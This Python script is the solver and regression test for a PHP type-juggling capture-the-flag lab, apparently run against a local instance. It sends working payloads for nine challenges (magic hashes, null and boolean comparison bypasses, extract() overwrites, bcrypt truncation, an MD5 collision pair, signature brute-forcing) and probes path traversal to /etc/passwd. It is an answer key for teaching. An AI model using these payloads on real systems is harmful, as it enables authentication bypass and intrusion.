#!/usr/bin/env python3
"""Solves every challenge of the PHP type juggling lab the intended way, over HTTP only.

    python3 labs/type-juggling/tests/solve.py                # all nine
    python3 labs/type-juggling/tests/solve.py magic jackpot  # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "type-juggling"
APP = os.environ.get("JUGGLE_APP_URL", "http://127.0.0.1:8340")
URLS = [APP]

web = Client(APP)
JSON = {"Accept": "application/json"}

# Two different 128-byte messages with the same MD5 (Wang and Yu, 2004).
ONE = ("d131dd02c5e6eec4693d9a0698aff95c2fcab58712467eab4004583eb8fb7f8955ad340609f4b30283e488832571415a"
       "085125e8f7cdc99fd91dbdf280373c5bd8823e3156348f5bae6dacd436c919c6dd53e2b487da03fd02396306d248cda0"
       "e99f33420f577ee8ce54b67080a80d1ec69821bcb6a8839396f9652b6ff72a70")
TWO = ("d131dd02c5e6eec4693d9a0698aff95c2fcab50712467eab4004583eb8fb7f8955ad340609f4b30283e4888325f1415a"
       "085125e8f7cdc99fd91dbd7280373c5bd8823e3156348f5bae6dacd436c919c6dd53e23487da03fd02396306d248cda0"
       "e99f33420f577ee8ce54b67080280d1ec69821bcb6a8839396f965ab6ff72a70")


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[-300:]))
    return found.pop()


def play(round_, query="", **form):
    """Answers a round with form fields. Returns what the host says."""
    return web.post("/round/%s%s" % (round_, query), form, headers=JSON).json()["host"]


def play_json(round_, answer):
    return web.request("POST", "/round/" + round_, json_body=answer, headers=JSON).json()["host"]


# 1 ---------------------------------------------------------------------------------------
def truth():
    """JSON can carry a boolean, and true == "any word"."""
    need("Wrong" in play_json("truth", {"answer": "kestrel"}), "a wrong word should be wrong")
    need("Wrong" in play_json("truth", {"answer": 0}), "zero should not equal a word in PHP 8")
    return one_flag(play_json("truth", {"answer": True}), "truth")


# 2 ---------------------------------------------------------------------------------------
def nothing():
    """No code was texted, so the code is null, and "" == null. The form insists on six digits: the server does not."""
    need("not the code" in play("nothing", code="000000"), "a guessed code should be refused")
    return one_flag(play("nothing", code=""), "nothing")


# 3 ---------------------------------------------------------------------------------------
def magic():
    """Two texts that look like 0e+digits are both the number zero: any other "magic hash" is equal to the one on the card."""
    need("every list" in play("magic", answer="240610708"), "the well-known answer should be refused")
    need("Wrong" in play("magic", answer="kestrel"), "an ordinary answer should be wrong")
    return one_flag(play("magic", answer="QNKCDZO"), "magic")


# 4 ---------------------------------------------------------------------------------------
def numbers():
    """1000 written another way: 1e3 is a number for ==, and has no "1000" in it."""
    need("already said" in play("numbers", answer="1000.0"), "anything with 1000 in it should be refused")
    need("Wrong" in play("numbers", answer="999"), "a wrong number should be wrong")
    return one_flag(play("numbers", answer="1e3"), "numbers")


# 5 ---------------------------------------------------------------------------------------
def regex():
    """$ also matches just before a final newline, so "host\\n" is small letters only, and is not "host"."""
    need("taken" in play("regex", name="host"), "the name itself should be taken")
    need("Small letters" in play("regex", name="host "), "a space should be refused")
    return one_flag(play("regex", name="host\n"), "regex")


# 6 ---------------------------------------------------------------------------------------
def extract():
    """extract() turns request fields into variables, including one that already existed."""
    need("Wrong" in play("extract", answer="x"), "a guess should be wrong")
    return one_flag(play("extract", answer="x", correct="x"), "extract")


# 7 ---------------------------------------------------------------------------------------
def bcrypt():
    """bcrypt reads 72 bytes. The pepper takes 64, so only the first 8 characters of the password count."""
    need("Wrong password" in play("bcrypt", password="studio7-"), "a wrong start should be refused")
    return one_flag(play("bcrypt", password="studio8-and-then-whatever"), "bcrypt")


# 8 ---------------------------------------------------------------------------------------
def collision():
    """No juggling left: === wants a real collision, and MD5 has had public ones since 2004."""
    need("same entry" in play("collision", one="61", two="61"), "the same entry twice should be refused")
    need("No tie" in play("collision", one="61", two="62"), "two ordinary entries should not tie")
    return one_flag(play("collision", one=ONE, two=TWO), "collision")


# 9 ---------------------------------------------------------------------------------------
def jackpot():
    """The signature is compared with ==. Sign nothing: send 0 and look for a ticket whose signature reads as zero."""
    need("not the signature" in play("jackpot", number="1", signature="deadbeef"), "a made-up signature should be refused")
    for number in range(1, 40000):
        said = play("jackpot", number=str(number), signature="0")
        if "FLAG{" in said:
            return one_flag(said, "jackpot")
    raise AssertionError("no ticket below 40000 has a signature that reads as zero")


CHALLENGES = [
    ("truth", truth), ("nothing", nothing), ("magic", magic), ("numbers", numbers), ("regex", regex),
    ("extract", extract), ("bcrypt", bcrypt), ("collision", collision), ("jackpot", jackpot),
]


# What must NOT work: a trick that belongs to one round must not win another.
def isolation():
    problems = []
    for round_, form in (("magic", {"answer[]": "x"}), ("numbers", {"answer[]": "1000"}), ("regex", {"name[]": "host"}), ("bcrypt", {"password[]": "x"}),
                         ("jackpot", {"number": "1", "signature[]": "0"}), ("collision", {"one[]": "61", "two[]": "62"}), ("nothing", {"code": "0"}),
                         ("extract", {"answer": "x"}), ("jackpot", {"number": "1", "signature": "true"})):
        if FLAG_RE.search(web.post("/round/" + round_, form, headers=JSON).text):
            problems.append("%s gives its prize to %r" % (round_, form))
    for answer in (None, False, 0, "", [], ["x"], {"a": 1}):
        if FLAG_RE.search(json.dumps(play_json("truth", {"answer": answer}))):
            problems.append("truth gives its prize to %r" % (answer,))
    for path in ("/rounds/truth.php", "/lib/bootstrap.php", "/etc/websec/app.php", "/round/..%2f..%2f..%2fetc%2fpasswd"):
        reply = web.get(path)
        if reply.status == 200 and ("secret(" in reply.text or "flags" in reply.text or "root:" in reply.text):
            problems.append("%s is served" % path)
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        results += [("isolation", None, 0.0, problem) for problem in problems]
    return results


if __name__ == "__main__":
    failed = 0
    for slug, flag, seconds, error in solve_all(set(sys.argv[1:])):
        if error:
            failed += 1
        print("%-4s %-14s %5.1fs  %s" % ("FAIL" if error else "ok", slug, seconds, error or flag or ""))
    sys.exit(1 if failed else 0)
